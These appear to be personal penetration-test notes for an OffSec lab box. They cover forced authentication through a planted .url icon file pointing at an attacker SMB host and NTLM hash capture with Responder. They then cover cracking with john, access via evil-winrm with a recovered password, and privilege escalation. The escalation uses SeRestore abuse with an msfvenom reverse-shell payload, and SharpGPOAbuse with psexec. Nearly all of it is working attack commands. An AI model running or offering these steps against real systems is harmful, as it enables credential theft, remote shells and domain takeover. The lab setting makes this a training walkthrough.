wrteiBLE SMB share

writeable share 
use icon file
```
┌──(kali㉿kali)-[~]
└─$ cat @hax.url 
[InternetShortcut]
URL=anything
WorkingDirectory=anything
IconFile=\\192.168.45.245\%USERNAME%.icon
IconIndex=1
```

sudo responder -I tun0 -v  

use icon file

wait for ntlm and username 
$ john hash.txt --wordlist=/usr/share/wordlists/rockyou.

```
 evil-winrm -i 192.168.120.116 -u anirudh -p "SecureHM" -s .
```

# priv 

1. 
se restore - https://github.com/dxnboy/redteam/blob/master/SeRestoreAbuse.exe?source=post_page-----158516460860---------------------------------------
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<YOUR tun0 IP> LPORT=80 -f exe -o reverse.exe 
./serestore.exe reverse.exe


2. 
Get-GPO -Name "Default Domain Policy"
```
Get-NetGPO
```
Get-GPPermission -Guid 31b2f340-016d-11d2-945f-00c04fb984f9 -TargetType User -TargetName anirudh
https://github.com/byronkg/SharpGPOAbuse/tree/main/SharpGPOAbuse-master?source=post_page-----158516460860---------------------------------------
```
./SharpGPOAbuse.exe --AddLocalAdmin --UserAccount anirudh --GPOName "Default Domain Policy"
```
```
gpupdate /force
```

```
python3 /usr/share/doc/python3-impacket/examples/psexec.py vault.offsec/anirudh:SecureHM@192.168.120.116
```